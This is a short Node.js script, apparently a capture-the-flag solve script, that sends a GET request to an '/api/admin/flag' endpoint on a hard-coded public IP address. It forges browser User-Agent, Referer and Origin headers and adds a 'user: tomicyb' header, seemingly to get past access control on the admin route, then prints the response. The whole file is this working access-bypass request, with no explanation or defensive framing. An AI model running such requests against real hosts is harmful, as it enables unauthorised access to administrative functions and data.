
const http = require("http");

const options = {
  hostname: "147.93.72.212",
  port: 3003,
  path: "/api/admin/flag",
  method: "GET",
  headers: {
    "User-Agent": "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0",
    "Accept": "text/html,application/json,application/xhtml+xml;q=0.9,*/*;q=0.8",
    "Referer": "http://147.93.72.212:8085/admin/flag",
    "Origin": "http://147.93.72.212:8085",
    "user": "tomicyb"
  }
};

const req = http.request(options, (res) => {
  console.log("Status:", res.statusCode);
  console.log("Headers:", res.headers);

  let body = "";
  res.on("data", chunk => body += chunk);
  res.on("end", () => {
    console.log("\nBody:\n", body);
  });
});

req.on("error", (e) => {
  console.error("Request error:", e);
});

req.end();
